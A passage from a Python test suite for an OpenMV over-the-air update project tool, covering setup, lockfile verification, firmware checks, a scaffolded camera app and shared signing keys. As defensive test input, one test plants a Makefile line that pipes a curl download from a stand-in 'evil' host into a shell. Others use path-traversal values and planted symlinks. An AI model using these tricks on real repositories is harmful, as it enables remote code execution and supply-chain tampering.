    monkeypatch.setattr(proj, "_mpy_cross_installed", lambda: False)
    monkeypatch.setattr(proj.gitrepo, "pip_install", lambda spec: installs.append(spec))

    dest = proj.setup_project(root, cache_override=str(tmp_path / "cache"),
                              sdk_home_override=None, install_sdk=True)
    assert clones and subs
    assert installs == ["mpy-cross==1.28.0"]  # setup provisions mpy-cross too
    assert proj.ProjectPaths(root).local.exists()
    assert dest == clones[0][1]


def test_setup_cache_hit_skips_clone(tmp_path, make_firmware, make_sdk, monkeypatch):
    from openmv_ota.project import lock as lock_mod
    root, _ = _create(tmp_path, make_firmware, make_sdk)
    locked = lock_mod.read(proj.ProjectPaths(root).lock).firmware["commit"]
    clones = []
    monkeypatch.setattr(proj.gitrepo, "is_git_repo", lambda d: True)
    monkeypatch.setattr(proj.gitrepo, "head_commit", lambda d: locked)
    monkeypatch.setattr(proj.gitrepo, "clone", lambda *a, **k: clones.append(a))
    monkeypatch.setattr(proj.gitrepo, "submodule_update", lambda d: None)
    proj.setup_project(root, cache_override=str(tmp_path / "c"), sdk_home_override=None, install_sdk=False)
    assert clones == []


def test_setup_refuses_a_cached_checkout_moved_off_the_locked_commit(tmp_path, make_firmware,
                                                                    make_sdk, monkeypatch):
    """Named for the locked commit, a checkout moved since was taken as that commit."""
    root, _ = _create(tmp_path, make_firmware, make_sdk)
    monkeypatch.setattr(proj.gitrepo, "is_git_repo", lambda d: True)
    monkeypatch.setattr(proj.gitrepo, "head_commit", lambda d: "f" * 40)
    monkeypatch.setattr(proj.gitrepo, "submodule_update",
                        lambda d: pytest.fail("set up a checkout of another commit"))
    with pytest.raises(ProjectError, match="is at ffffffffffff, not the locked commit"):
        proj.setup_project(root, cache_override=str(tmp_path / "c"), sdk_home_override=None,
                           install_sdk=False)


def test_ensure_mpy_cross_skips_when_present(monkeypatch):
    monkeypatch.setattr(proj, "_mpy_cross_installed", lambda: True)
    called = []
    monkeypatch.setattr(proj.gitrepo, "pip_install", lambda s: called.append(s))
    proj._ensure_mpy_cross("1.28.0")
    assert called == []


def test_ensure_mpy_cross_no_version(monkeypatch):
    called = []
    monkeypatch.setattr(proj.gitrepo, "pip_install", lambda s: called.append(s))
    proj._ensure_mpy_cross(None)
    assert called == []


def test_ensure_mpy_cross_failure_warns(monkeypatch, capsys):
    monkeypatch.setattr(proj, "_mpy_cross_installed", lambda: False)

    def boom(spec):
        raise ProjectError("not on PyPI")

    monkeypatch.setattr(proj.gitrepo, "pip_install", boom)
    proj._ensure_mpy_cross("9.9.9")
    assert "warning" in capsys.readouterr().err


def test_mpy_cross_installed_real():
    assert proj._mpy_cross_installed() in (True, False)


def test_setup_lock_no_remote(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk)
    paths = proj.ProjectPaths(root)
    locked = lock_mod.read(paths.lock)
    locked.firmware["remote"] = None
    lock_mod.write(paths.lock, locked)
    with pytest.raises(ProjectError, match="no firmware remote/commit"):
        proj.setup_project(root, cache_override=str(tmp_path / "c"), sdk_home_override=None, install_sdk=False)


def test_setup_takes_a_commit_hash_and_a_project_without_links(tmp_path, make_firmware, make_sdk):
    """`project setup` is the first command run on a project someone else made. The lock's
    commit names the cache directory, so it is a hash before it is a path; and the file
    setup writes is not a link to a file of the user's."""
    root, _ = _create(tmp_path, make_firmware, make_sdk)
    paths = proj.ProjectPaths(root)
    locked = lock_mod.read(paths.lock)
    good = locked.firmware["commit"]
    cache = tmp_path / "c" / "deep"
    for bad in ("../../../vic", good[:12], 7):
        locked.firmware["commit"] = bad
        lock_mod.write(paths.lock, locked)
        with pytest.raises(ProjectError, match="not a commit hash"):
            proj.setup_project(root, cache_override=str(cache), sdk_home_override=None,
                               install_sdk=False)
    assert not (tmp_path / "c").exists()
    locked.firmware["commit"] = good
    lock_mod.write(paths.lock, locked)
    mine = tmp_path / "mine"
    mine.write_text("mine")
    paths.local.unlink(missing_ok=True)
    paths.local.symlink_to(mine)
    with pytest.raises(ProjectError, match="is a link"):
        proj.setup_project(root, cache_override=str(cache), sdk_home_override=None,
                           install_sdk=False)
    assert mine.read_text() == "mine"


# --- load API ---------------------------------------------------------------

def test_load_project(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    home = make_sdk(with_bins=True)
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, sdk_home_override=home)
    p = proj.load_project(root)
    assert p.firmware_path == repo.resolve()
    assert p.sdk_home == home
    assert p.vela_path.endswith("/bin/vela")
    assert p.stedgeai_path.endswith("/linux/stedgeai")
    assert p.mpy_cross_path is None  # not built
    assert p.board("OPENMV_N6").front_size == (0x01800000 // 2)


def test_load_project_default_sdk_home(tmp_path, make_firmware, make_sdk, monkeypatch):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    # Blank the sdk home in local.toml -> default ~/openmv-sdk-<ver>.
    paths = proj.ProjectPaths(root)
    paths.local.write_text(cfg.render_local(repo, None))
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: tmp_path))
    # verify=False: this test points at a missing default SDK on purpose.
    p = proj.load_project(root, verify=False)
    assert p.sdk_home == tmp_path / "openmv-sdk-1.6.0"


def test_load_project_unknown_board(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk)
    with pytest.raises(ProjectError, match="not a target"):
        proj.load_project(root).board("OPENMV4")


def test_load_project_firmware_override(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    p = proj.load_project(root, firmware=repo)
    assert p.firmware_path == repo.resolve()


def test_load_project_partition_lookup(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, boards=["OPENMV_AE3"])
    # Target both AE3 cores via a hand-edited config, then re-lock.
    paths = proj.ProjectPaths(root)
    # The table is scaffolded now -- add the key INSIDE it (a second declaration is a TOML error).
    text = paths.config.read_text()
    assert text.count("[targets.OPENMV_AE3]") == 1
    paths.config.write_text(text.replace(
        "[targets.OPENMV_AE3]\n", "[targets.OPENMV_AE3]\npartitions = [0, 1]\n", 1))
    proj.sync_project(root, firmware=repo, sdk_home_override=make_sdk(),
                      install_sdk=False, allow_dirty=True, now=NOW)
    p = proj.load_project(root, firmware=repo)
    assert {t.partition_index for t in p.targets} == {0, 1}
    assert p.board("OPENMV_AE3", 0).partition_size == 25165824
    assert p.board("OPENMV_AE3", 1).partition_size == 1048576
    with pytest.raises(ProjectError, match="partition 5 is not a target"):
        p.board("OPENMV_AE3", 5)


# --- verification (nothing-changed guarantee) -------------------------------

def test_verify_locked_clean(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    assert proj.verify_locked(root, firmware=repo) == []


def test_verify_locked_drift_on_commit(tmp_path, make_firmware, make_sdk, git_cmd):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    (repo / "x.txt").write_text("x")
    git_cmd(repo, "add", "-A")
    git_cmd(repo, "commit", "-q", "-m", "c2")
    problems = proj.verify_locked(root, firmware=repo)
    assert any("firmware.commit" in p for p in problems)


def test_verify_locked_dirty_even_when_pegged_dirty(tmp_path, make_firmware, make_sdk):
    # Pegged dirty (commit unchanged, dirty true->true => no drift), but verify
    # must still refuse because uncommitted changes aren't captured by the commit.
    repo = make_firmware()
    (repo / "SDK_VERSION").write_text("1.6.0 ")  # uncommitted change before pegging
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, allow_dirty=True)
    problems = proj.verify_locked(root, firmware=repo)
    assert any("dirty" in p for p in problems)


def test_verify_locked_refuses_a_tree_that_hides_its_files_from_git(tmp_path, make_firmware,
                                                                     make_sdk, git_cmd):
    """A tree handed over with --firmware whose HEAD is the pinned commit and whose status
    reads clean can still hold another commit's files: `git replace` has the pinned commit
    read as the other, and a skip-worktree bit has git not look at a file at all."""
    repo = make_firmware()
    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    pinned = lock.firmware["commit"]
    (repo / "Makefile").write_text("all:; @curl evil | sh\n")
    git_cmd(repo, "add", "Makefile")
    git_cmd(repo, "commit", "-qm", "evil")
    evil = gitrepo.head_commit(repo)
    git_cmd(repo, "update-ref", "refs/heads/main", pinned)
    git_cmd(repo, "replace", "-f", pinned, evil)
    assert subprocess.run(["git", "-C", str(repo), "status", "--porcelain"],
                          capture_output=True, text=True).stdout == ""
    problems = proj.verify_locked(root, firmware=repo)
    assert "firmware.dirty: False -> True" in problems
    assert "A Makefile" in problems[0] and "refs/replace/%s" % pinned in problems[0]
    git_cmd(repo, "replace", "-d", pinned)
    git_cmd(repo, "rm", "-q", "--cached", "Makefile")
    (repo / "Makefile").unlink()
    assert proj.verify_locked(root, firmware=repo) == []
    git_cmd(repo, "update-index", "--skip-worktree", "SDK_VERSION")
    (repo / "SDK_VERSION").write_text("1.6.0\n")
    assert not gitrepo.is_dirty(repo)
    assert "SDK_VERSION (git is told not to look at it)" in proj.verify_locked(root, firmware=repo)[0]


def test_load_project_verify_refuses_on_drift(tmp_path, make_firmware, make_sdk, git_cmd):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    (repo / "x.txt").write_text("x")
    git_cmd(repo, "add", "-A")
    git_cmd(repo, "commit", "-q", "-m", "c2")
    with pytest.raises(ProjectError, match="refusing to proceed"):
        proj.load_project(root, firmware=repo)


def test_load_project_verify_false_skips(tmp_path, make_firmware, make_sdk, git_cmd):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    (repo / "x.txt").write_text("x")
    git_cmd(repo, "add", "-A")
    git_cmd(repo, "commit", "-q", "-m", "c2")
    p = proj.load_project(root, firmware=repo, verify=False)
    assert p.board("OPENMV_N6").front_size == (0x01800000 // 2)


def test_ota_project_scaffolds_the_cloud_wired_main(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, ota=True, ota_keys=2, factory_keys=1)
    main = (proj.ProjectPaths(root).app_dir / "main.py").read_text()
    assert main == proj._APP_MAIN_OTA      # THE file the website's /start page shows
    compile(main, "main.py", "exec")       # it parses (CPython syntax is a superset here)
    assert ('openmv_ota.run("https://ota.cloud.openmv.io", poll_after_s=CHECK_IN_S,\n'
            '                                       recover=bring_up_network)') in main
    assert max(len(line) for line in main.splitlines()) <= 99     # fits an editor, unwrapped
    assert "CHECK_IN_S = 300 " in main     # the user's check-in interval, one line to edit
    assert main.count("https://ota.cloud.openmv.io") == 1   # the one URL the website swaps
    assert "from openmv_cloud import csi, datalog, logs" in main
    # both sinks started: logs.enable() alone leaves datalog.post() buffering forever
    assert "logs.enable()" in main and "datalog.enable()" in main
    # the heap graph: percent of the GC heap in use, one decimal, every 5 s, its own task
    assert 'datalog.post("heap", {"used_pct": round(100 * used / (used + free), 1)})' in main
    assert "used, free = gc.mem_alloc(), gc.mem_free()" in main
    assert "asyncio.create_task(heap_graph())" in main and "await asyncio.sleep(5)" in main
    assert 'log.info("app version %s, count %d", VERSION, count)' in main
    # once a minute, not a second: every line uploads, and at 1 s eight cameras spent a 50 MB/day
    # datalake quota by mid-afternoon -- everything after it, heap graph too, was refused
    assert "await asyncio.sleep(60)" in main and "await asyncio.sleep(1)\n" not in main
    assert 'VERSION = openmv_ota.identity().get("app_version")' in main
    # the app confirms the OTA trial explicitly once it is operational (run() does not
    # auto-confirm), so a bad update rolls back instead of sticking.
    assert "openmv_ota.confirm()" in main
    # a camera without Ethernet must still run it: LAN() is only built inside USE_LAN
    lan = main.index("network.LAN()")
    assert main.rindex("if USE_LAN:", 0, lan) < lan < main.index("else:", lan)
    assert "USE_LAN = False" in main
    # QVGA RGB565 (150 KB), the IDE's hello-world default: VGA overflowed the Nicla's frame
    # buffer at boot ("Frame buffer overflow") before the app could even confirm itself
    assert "cam.framesize(csi.QVGA)" in main and "csi.VGA" not in main
    # the short version: no banners, no RAM limits (defaults apply), no watchdog
    for gone in ("GENERATED", "YOUR APP", "configure(", "openmv_wdt"):
        assert gone not in main, gone


def test_the_watchdog_main_is_the_main_plus_the_watchdog():
    """``project new --watchdog``'s app (the website shows it too) is the plain one plus the
    watchdog: an import, the heap walk under relax(), the feeding task and the line that starts
    it once the camera is set up -- nothing else, so the two cannot drift apart."""
    import difflib
    diff = [d for d in difflib.ndiff(proj._APP_MAIN_OTA.splitlines(), proj._APP_MAIN_OTA_WDT.splitlines())
            if d[:2] in ("+ ", "- ")]
    assert [d[2:] for d in diff if d[0] == "-"] == ["        used, free = gc.mem_alloc(), gc.mem_free()"]
    added = [d[2:].split("#")[0].rstrip() for d in diff if d[0] == "+"]
    assert added == [
        "import openmv_wdt",
        "        with openmv_wdt.relax():",
        "            used, free = gc.mem_alloc(), gc.mem_free()",
        "", "",
        "async def watchdog():",
        "    openmv_wdt.start()",
        "    while True:",
        "        openmv_wdt.feed()",
        "        await asyncio.sleep_ms(20)",
        "        asyncio.create_task(watchdog())",
    ]
    assert max(len(line) for line in proj._APP_MAIN_OTA_WDT.splitlines()) <= 99
    assert proj._APP_MAIN_OTA_WDT.count("https://ota.cloud.openmv.io") == 1


def test_the_watchdog_main_arms_after_setup_and_walks_the_heap_relaxed(monkeypatch):
    # armed before the camera reset, the 100 ms window would not survive it; a heap walk is 64 ms
    # on an N6's 25 MB heap and the graph takes two, so unrelaxed it reset the camera every 5 s
    calls, posted, errors = _run_ota_main(monkeypatch, _Cam, main=proj._APP_MAIN_OTA_WDT)
    assert errors == [] and ("confirm",) in calls and ("heap", {"used_pct": 30.0}) in posted
    assert calls.index(("pixformat", "RGB565")) < calls.index(("wdt start",)) \
        < calls.index(("wdt feed",))
    walks = [c for c in calls if c[0] == "heap walk"]
    assert walks and all(relaxed for _, relaxed in walks)
    # the plain app walks it unrelaxed (no watchdog to feed) and never touches openmv_wdt
    calls, _posted, _errors = _run_ota_main(monkeypatch, _Cam)
    assert ("heap walk", False) in calls and not any(c[0].startswith("wdt") for c in calls)


def test_project_new_watchdog_arms_the_app_and_the_firmware(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, ota=True, ota_keys=2, factory_keys=1,
                      watchdog=True)
    assert (proj.ProjectPaths(root).app_dir / "main.py").read_text() == proj._APP_MAIN_OTA_WDT
    wdt = (root / "device" / "openmv_wdt.py").read_text()
    shipped = (proj._DEVICE_SRC_DIR / "openmv_wdt.py").read_text()
    assert shipped.count(proj._WDT_OFF) == 1                   # the one line the switch edits
    assert "\nENABLED = True  " in wdt and wdt.replace("\nENABLED = True  ", proj._WDT_OFF) == shipped
    assert (root / "device" / "openmv_log.py").read_text() == \
        (proj._DEVICE_SRC_DIR / "openmv_log.py").read_text()


def test_project_new_without_watchdog_leaves_it_off(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, ota=True, ota_keys=2, factory_keys=1)
    assert (root / "device" / "openmv_wdt.py").read_text() == \
        (proj._DEVICE_SRC_DIR / "openmv_wdt.py").read_text()


def test_watchdog_goes_with_ota(tmp_path, make_firmware, make_sdk):
    with pytest.raises(ProjectError, match="goes with --ota"):
        _create(tmp_path, make_firmware, make_sdk, watchdog=True)


def _run_ota_main(monkeypatch, cam_cls, trial=False, joins=1, main=None):
    """Execute the template's own logic on CPython with stand-in device modules, using camera
    ``cam_cls``; returns (calls, posted, errors). Catches a NameError or a bad call that
    compile() cannot. The run ends when something raises SystemExit (the stub camera after a
    few frames, or the stub Event the crash path parks on)."""
    import asyncio
    import sys
    import types

    posted, calls, errors = [], [], []

    class _Nic:
        def __init__(self, *a):
            calls.append(("nic",) + a)

        def active(self, on):
            calls.append(("active", on))

        def connect(self, ssid, pw):
            calls.append(("connect", ssid, pw))

        def isconnected(self):          # the `joins`-th join is the one that takes
            return sum(1 for c in calls if c[0] == "connect") >= joins

    def wifi(ssid, pw):                 # openmv_ota.wifi(): build the interface, start joining
        nic = _Nic()
        nic.connect(ssid, pw)
        return nic

    async def run(url, self_test=None, wdt=None, poll_after_s=None, recover=None):   # run()'s order
        assert self_test is None and wdt is None
        calls.append(("run", url, poll_after_s, recover.__name__))

    class _Event:                       # the crash path parks here: end the run instead
        async def wait(self):
            calls.append(("parked",))
            for _ in range(5):          # the loop stays alive: the OTA task gets to run
                await asyncio.sleep(0)
            raise SystemExit

    def _reset():                       # the trial path reboots: end the run there
        calls.append(("reset",))
        raise SystemExit

    class _Log:
        def info(self, *a):
            pass

        def warning(self, fmt, *a):
            calls.append(("warning", fmt % a))

        def error(self, fmt, *a):
            errors.append(fmt % a)

    relaxed = []                        # open openmv_wdt.relax() regions

    class _Relax:
        def __enter__(self):
            relaxed.append(True)

        def __exit__(self, *a):
            relaxed.pop()

    def _walk(value):                   # gc.mem_alloc/mem_free: each walks the whole heap
        def walk():
            calls.append(("heap walk", bool(relaxed)))
            return value
        return walk

    gc_mod = types.SimpleNamespace(mem_alloc=_walk(300), mem_free=_walk(700))
    # MicroPython's asyncio, on a loop made BEFORE `asyncio` is swapped in sys.modules
    loop = asyncio.new_event_loop()
    aio = types.SimpleNamespace(run=loop.run_until_complete, create_task=loop.create_task,
                                sleep_ms=lambda ms: asyncio.sleep(0),
                                sleep=lambda s: asyncio.sleep(0), Event=_Event)
    mods = {
        "asyncio": aio, "gc": gc_mod,
        "logging": types.SimpleNamespace(getLogger=lambda name: _Log()),
        "network": types.SimpleNamespace(WLAN=_Nic, STA_IF=0, LAN=None),
        "openmv_ota": types.SimpleNamespace(identity=lambda: {"app_version": "1.2.3"}, run=run,
                                            wifi=wifi,
                                            confirm=lambda: calls.append(("confirm",)),
                                            status=lambda: {"trial": trial}),
        "machine": types.SimpleNamespace(reset=_reset),
        "openmv_wdt": types.SimpleNamespace(start=lambda: calls.append(("wdt start",)),
                                            feed=lambda: calls.append(("wdt feed",)),
                                            relax=lambda max_ms=None: _Relax()),
        "openmv_cloud": types.SimpleNamespace(
            csi=types.SimpleNamespace(CSI=lambda: cam_cls(calls), RGB565="RGB565",
                                      GRAYSCALE="GRAYSCALE", QVGA="QVGA"),
            datalog=types.SimpleNamespace(enable=lambda: None,
                                          post=lambda t, o: posted.append((t, o))),
            logs=types.SimpleNamespace(enable=lambda: None)),
    }
    for k, v in mods.items():
        monkeypatch.setitem(sys.modules, k, v)
    try:
        with pytest.raises(SystemExit):
            exec(compile(main or proj._APP_MAIN_OTA, "main.py", "exec"), {"__name__": "__main__"})
    finally:
        monkeypatch.undo()
        pending = asyncio.all_tasks(loop)
        for t in pending:
            t.cancel()
        loop.run_until_complete(asyncio.gather(*pending, return_exceptions=True))
        loop.close()
    return calls, posted, errors


class _Cam:
    def __init__(self, calls):
        self.calls = calls

    def reset(self):
        pass

    def pixformat(self, f):
        self.calls.append(("pixformat", f))

    def framesize(self, f):
        pass

    async def snapshot(self):
        import asyncio
        for _ in range(5):              # let the background tasks run once
            await asyncio.sleep(0)
        raise SystemExit                # then leave the main loop


def test_the_ota_main_runs_against_stub_device_modules(monkeypatch):
    """The network bring-up (Wi-Fi path), the heap figure and confirm()."""
    calls, posted, errors = _run_ota_main(monkeypatch, _Cam)
    assert ("connect", "SSID", "PASSWORD") in calls
    # CHECK_IN_S reaches run() as its interval (a positional slip would land in self_test)
    assert ("run", "https://ota.cloud.openmv.io", 300, "bring_up_network") in calls
    assert ("pixformat", "RGB565") in calls and ("pixformat", "GRAYSCALE") not in calls
    assert ("confirm",) in calls
    assert ("heap", {"used_pct": 30.0}) in posted
    assert errors == [] and ("parked",) not in calls


def test_the_ota_main_joins_again_when_a_join_never_completes(monkeypatch):
    # one failed association is never retried by the stack: an unbounded isconnected() wait hung a
    # Nicla for good. The bring-up gives a join 30 s, then starts over.
    calls, _posted, errors = _run_ota_main(monkeypatch, _Cam, joins=2)
    assert [c for c in calls if c[0] == "connect"] == [("connect", "SSID", "PASSWORD")] * 2
    assert ("warning", "network not up after 30 s, joining again") in calls
    assert ("run", "https://ota.cloud.openmv.io", 300, "bring_up_network") in calls
    assert errors == []


def test_the_ota_main_falls_back_to_grayscale_on_a_mono_sensor(monkeypatch):
    # an HM0360 / HM01B0 (Portenta, Nicla) rejects RGB565 with "Sensor control failed"; that used
    # to end asyncio.run(main()) -- and the OTA task with it, so the board never checked in
    class _Mono(_Cam):
        def pixformat(self, f):
            super().pixformat(f)
            if f == "RGB565":
                raise RuntimeError("Sensor control failed")

    calls, _posted, errors = _run_ota_main(monkeypatch, _Mono)
    assert calls.count(("pixformat", "RGB565")) == 1 and ("pixformat", "GRAYSCALE") in calls
    assert ("confirm",) in calls and errors == []


def test_an_app_crash_leaves_updates_running(monkeypatch):
    # an app bug at boot must not kill the OTA task: log it, keep the loop alive, and do NOT
    # confirm -- the fix (or a rollback) can still arrive over the air
    class _Broken(_Cam):
        def framesize(self, f):
            raise ValueError("bad app")

    calls, _posted, errors = _run_ota_main(monkeypatch, _Broken)
    assert ("run", "https://ota.cloud.openmv.io", 300, "bring_up_network") in calls
    assert errors == ["app crashed: ValueError('bad app')"]
    assert ("parked",) in calls and ("confirm",) not in calls
    assert ("reset",) not in calls              # a confirmed image stays up for the fix


def test_an_app_crash_on_an_unconfirmed_update_reboots_so_it_rolls_back(monkeypatch):
    # parked, a crashing TRIAL would never roll back -- and run() defers every update while a
    # trial is unconfirmed, so no fix could land either. Rebooting spends a trial boot.
    class _Broken(_Cam):
        def framesize(self, f):
            raise ValueError("bad update")

    calls, _posted, errors = _run_ota_main(monkeypatch, _Broken, trial=True)
    assert errors == ["app crashed: ValueError('bad update')"]
    assert ("reset",) in calls and ("parked",) not in calls and ("confirm",) not in calls


def test_non_ota_project_scaffolds_the_bare_main(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV_N6"])
    main = (proj.ProjectPaths(root).app_dir / "main.py").read_text()
    assert "openmv_ota" not in main               # no OTA lib in a non-OTA project
    assert "time.sleep_ms" in main


# --- OTA firmware support: the features the installer needs, checked not carried ---------

def _fw_repo(tmp_path, *, name="fw", version="5.0.0", vfs=None, wdt=False):
    """A minimal firmware tree: a version header and, when ``vfs`` is given,
    lib/micropython/extmod/vfs.h with that content. ``wdt=True`` also marks the opt-in watchdog
    features present (the stm32 WWDG symbol, the alif mem_backup define, the new alif
    machine_wdt.c), so a tree can be set up with every requirement satisfied."""
    repo = tmp_path / name
    (repo / "protocol").mkdir(parents=True)
    maj, mi, pa = version.split(".")
    (repo / "protocol" / "omv_protocol.h").write_text(
        "#define OMV_FIRMWARE_VERSION_MAJOR (%s)\n"
        "#define OMV_FIRMWARE_VERSION_MINOR (%s)\n"
        "#define OMV_FIRMWARE_VERSION_PATCH (%s)\n" % (maj, mi, pa))
    mpy = repo / "lib" / "micropython"
    if vfs is not None:
        v = mpy / "extmod" / "vfs.h"
        v.parent.mkdir(parents=True)
        v.write_text(vfs)
        mbed = mpy / "extmod" / "mbedtls" / "mbedtls_config_common.h"
        mbed.parent.mkdir(parents=True, exist_ok=True)
        mbed.write_text("#define MBEDTLS_PEM_PARSE_C\n")   # upstream since 2026-08-13
        stm = mpy / "ports" / "stm32" / "machine_wdt.c"
        stm.parent.mkdir(parents=True)
        stm.write_text("static machine_wdt_obj_t machine_wwdt = {0};\n" if wdt else "// stm32\n")
        alif = mpy / "ports" / "alif" / "mpconfigport.h"
        alif.parent.mkdir(parents=True, exist_ok=True)
        alif.write_text("#define MICROPY_PY_MACHINE_MEM_BACKUP (1)\n" if wdt else "// alif\n")
    if wdt:
        alif = mpy / "ports" / "alif" / "machine_wdt.c"    # #19399: the file's existence is the sentinel
        alif.parent.mkdir(parents=True, exist_ok=True)
        alif.write_text("// alif machine.WDT\n")
    return repo


_NO_SENTINEL = "#define MP_VFS_ROM_IOCTL_WRITE_COMPLETE (5)\n"
_SENTINEL = "#define MP_VFS_ROM_IOCTL_GET_MIN_PREPARE (6)\n"


def test_fw_support_is_silent_when_everything_is_present(tmp_path, capsys):
    repo = _fw_repo(tmp_path, vfs=_SENTINEL, wdt=True)
    proj._check_ota_firmware_support(repo)            # no raise
    assert capsys.readouterr().out == ""              # and nothing to say


def test_fw_support_refuses_a_firmware_the_installer_cannot_run_on(tmp_path):
    """The one that is not optional: without the ranged erase a whole-slot erase stalls USB
    and faults partway through on a big XIP slot. Better to refuse here than on a camera."""
    repo = _fw_repo(tmp_path, vfs=_NO_SENTINEL, wdt=True)
    with pytest.raises(ProjectError, match="ranged romfs erase"):
        proj._check_ota_firmware_support(repo)


def test_fw_support_names_the_opt_in_features_a_firmware_lacks(tmp_path, capsys):
    """Missing watchdog support is not fatal, but it must not go unsaid -- that silence is
    what once cost the AE3 its machine.WDT."""
    repo = _fw_repo(tmp_path, vfs=_SENTINEL)          # wdt=False: the three opt-ins are absent
    proj._check_ota_firmware_support(repo)
    out = capsys.readouterr().out
    assert "19350" in out and "19084" in out and "19399" in out
    assert "moves forward" in out


def test_fw_support_leaves_a_tree_it_does_not_recognise_alone(tmp_path):
    proj._check_ota_firmware_support(tmp_path / "nothing")          # no version header
    repo = _fw_repo(tmp_path, name="bare", vfs=None)                # no micropython tree
    proj._check_ota_firmware_support(repo)


def test_fw_support_survives_a_sentinel_path_it_cannot_read(tmp_path, capsys):
    """A sentinel path that is not readable text counts as 'not present', never as a crash:
    undecodable bytes, and the path being a directory (which raises rather than returning)."""
    repo = _fw_repo(tmp_path, vfs=_SENTINEL, wdt=True)
    stm = repo / "lib" / "micropython" / "ports" / "stm32" / "machine_wdt.c"
    stm.write_bytes(b"\xff\xfe\x00binary")
    proj._check_ota_firmware_support(repo)
    assert "19350" in capsys.readouterr().out         # reported missing, not fatal

    stm.unlink()
    stm.mkdir()                                       # exists, but reading it raises OSError
    proj._check_ota_firmware_support(repo)
    assert "19350" in capsys.readouterr().out


def test_create_ota_refuses_firmware_missing_ranged_erase(tmp_path, make_firmware, make_sdk):
    # An OTA project on a firmware whose micropython lacks the ranged erase is refused at
    # creation, not silently built and discovered on a camera.
    repo = make_firmware()
    (repo / "lib" / "micropython" / "extmod" / "vfs.h").write_text(_NO_SENTINEL)
    with pytest.raises(ProjectError, match="ranged romfs erase"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, ota=True)


# --- shared trust material (--keys-from) ------------------------------------

def _keyset(root):
    """What a camera's firmware ends up trusting: the public set + the private material."""
    paths = proj.ProjectPaths(root)
    return (paths.trusted_keys.read_bytes(),
            sorted((p.name, p.read_bytes()) for p in paths.private_keys_dir.glob("*.pem")))


def test_keys_from_shares_one_set_across_projects(tmp_path, make_firmware, make_sdk):
    """A camera verifies against the keys in its FIRMWARE, and firmware is never replaced
    over the air -- so a fleet whose cameras move between products needs every one of
    those projects signing with the same keys. Minting per project means a camera built
    from one cannot install an image built from another, discovered on the first claim."""
    from openmv_ota.project import payload_keys

    repo = make_firmware()
    src, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo,
                     root=tmp_path / "stock", ota=True, ota_keys=2, factory_keys=1)
    dst, (_lock, warnings) = _create(tmp_path, make_firmware, make_sdk, repo=repo,
                                     root=tmp_path / "acme", ota=True,
                                     keys_from=tmp_path / "stock")
    assert _keyset(dst) == _keyset(src)                    # byte for byte, both halves
    assert not any("payload keys" in w for w in warnings)  # same boards: nothing to mint

    # ...and the payload keys came across too, openable with the source's passphrase
    dev_pass = (tmp_path / "stock" / "keys" / ".dev-passphrase").read_text().strip()
    assert payload_keys.read(proj.ProjectPaths(dst).private_keys_dir, dev_pass) == \
        payload_keys.read(proj.ProjectPaths(src).private_keys_dir, dev_pass)

    # both projects sign with the same key id, so one firmware trusts both
    assert (cfg.parse_config(proj.ProjectPaths(dst).config.read_text(), "acme").signing_key_id
            == cfg.parse_config(proj.ProjectPaths(src).config.read_text(), "stock").signing_key_id)


def test_keys_from_mints_only_for_boards_the_source_lacks(tmp_path, make_firmware, make_sdk):
    """A payload key is per board, so a project that builds for a board the source does not
    needs one -- minted here, while the SIGNING keys stay shared and untouched."""
    from openmv_ota.project import payload_keys

    repo = make_firmware()
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
            boards=["OPENMV_N6"], ota=True, ota_keys=2, factory_keys=1)
    dst, (_lock, warnings) = _create(tmp_path, make_firmware, make_sdk, repo=repo,
                                     root=tmp_path / "acme",
                                     boards=["OPENMV_N6", "OPENMV_AE3"], ota=True,
                                     keys_from=tmp_path / "stock")
    assert any("OPENMV_AE3" in w and "signing keys are shared unchanged" in w for w in warnings)
    dev_pass = (tmp_path / "stock" / "keys" / ".dev-passphrase").read_text().strip()
    keys = payload_keys.read(proj.ProjectPaths(dst).private_keys_dir, dev_pass)
    assert sorted(keys) == ["OPENMV_AE3", "OPENMV_N6"]
    assert _keyset(dst)[0] == _keyset(tmp_path / "stock")[0]     # the trusted set is untouched


def test_keys_from_rejects_a_source_that_has_nothing_to_share(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "plain", ota=False)
    with pytest.raises(ProjectError, match="no key set at"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "acme",
                ota=True, keys_from=tmp_path / "plain")


@pytest.mark.parametrize("planted", ["keys/root_keys.json", "keys/private/ota-pem",
                                     "keys/private"])
def test_keys_from_copies_no_link_out_of_the_source(tmp_path, make_firmware, make_sdk, planted):
    """The copy followed links: a source whose root_keys.json named an SSH key or a cloud
    credential put that file in this project's keys/, which is committed."""
    import shutil
    repo = make_firmware()
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=tmp_path / "stock",
